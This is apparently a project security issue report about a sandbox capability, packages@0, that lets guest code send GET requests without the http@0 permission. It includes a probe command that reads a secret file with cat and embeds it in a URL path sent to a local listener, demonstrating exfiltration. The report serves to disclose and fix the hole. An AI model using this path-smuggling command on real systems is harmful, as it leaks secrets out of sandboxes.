# packages@0 sends GET requests to a guest-named directory without http@0

- STATUS: OPEN
- PRIORITY: 300
- TAGS: security,boundary

Found on 1 December by reading, while answering the owner on `20261201-093700-arch-03`; not yet
run in a browser. The owner, on such paths: "it's not close to as unsecure as it is to be able
to send HTTP requests or execute arbitrary Javascript, read files from the host etc. etc. This is
important."

## What the code does

- `packages@0` fetches a directory URL the guest writes into its mailbox
  (`host/packages/transport.mjs:83`, `:107`).
- The page's own image directory is fetched as the site's files; any other directory's files are
  admitted file by file by the page's HTTP policy (`page/network.mjs:27-34`, via
  `host/packages/packages.mjs` `packages-admit`), whether or not the image has `http@0`: the
  manifest (`host/packages/module.json`) depends on `runtime@0` only.
- An unconfigured policy admits any URL (`page/http-policy.mjs:170`, `:188`).

So an image given `packages@0` and not `http@0` can send GET requests with a path of its choosing
wherever the policy admits, including from an npm embedding that left `http@0` out to have no
network. 8 recipes declare `packages@0`.

## Done when

A browser test, both browsers: an image with `packages@0` and without `http@0` asks for another
directory (a 127.0.0.1 listener records what arrives) and nothing arrives; with `http@0` it works
under the policy as before. The fix the integrator proposed: another directory needs `http@0`
too, so `http@0` is the one way to the network. Part of the arch-03 plan when that resumes.

## State, 2 December 2026: confirmed in Chromium and Firefox (arch-03, hole H1)

Confirmed, both browsers, with a 127.0.0.1 listener on another port as the sink (it answers 404
and sends no CORS header). Probes and logs: `work/arch03-evidence/probes/packages-no-http.mjs`,
`probes/npm-embedding-packages.mjs`, `logs/packages-no-http.*.log`,
`logs/npm-embedding-packages.*.log`.

- The site's configuration (this tree, main `ff955a070`): image `default` (`hostModules` without
  `http@0`), no policy. `amy server http://127.0.0.1:SINK/leak/$(cat /tmp/s)/ && amy list` made
  the browser send `GET /leak/secret-of-the-session/amy-index.txt` to the other origin: an
  `Origin` header, no cookie, no referer. The path is the guest's, so a file's content leaves in
  it. amy then prints "I/O error": the answer is not readable without CORS, the request is sent.
- The npm embedding, released 0.1.9 from the local registry, the page of `docs/embedding.md`
  (`boot(mount, { images, image, modules })`, no `http`): the same GET arrived.
- Main's code, a page of one's own (`boot()` with `default`'s modules but `nena@0`, no `http@0`,
  no `http` option; `probes/packages-embedding-main.mjs`): the GET arrived, both browsers. Under
  the strict Content-Security-Policy `docs/embedding.md` recommends the browser refused it
  (`connect-src` falls back to `'self'`): the embedder's header, not Dolly's enforcement.
- The channel is two-way: a listener that answers CORS served `amy-index.txt`, and `amy list`
  showed its text to the guest (`probes/packages-no-http-inbound.mjs`, both browsers).
- Closed where a policy exists: with `policy: { rules: [] }` or a rule for another origin nothing
  arrived and amy printed "this page's HTTP policy does not admit it". A site `dolly-build` writes
  is in that case: its catalog gives a recipe without `HTTP` rows `{ rules: [] }`
  (`scripts/dolly-build.mjs` `siteHttpPolicy`).

Not measured: a rebuild route gives the image `http@0` (the build's modules), so the probe's
composed image with `packages@0` only showed `http@0` in `hostModules` and proves nothing more.

`test/perimeter-browser.mjs` (the plan's step 0: the site's `default` with and without a policy,
an embedding without `nena@0` and `http@0`, without and with an `http` option) fails on this hole
alone in both browsers, by design until step 1: without a policy, and in the embedding with or
without one, the GETs of `amy server` reach its listeners (with a rule, the one it admits). With
that assertion and the own-origin `/leak/` path set aside, it passes in Chromium and Firefox.
Step 1 is done when it passes as committed.

What is left: the fix and its test, step 1 of `work/arch03-evidence/PLAN.md`: another directory
is read only when the session has `http@0` enabled (the Worker's transport refuses with `EACCES`
before any `admit`), and an unconfigured policy is no longer what stands between `packages@0`
and the network.
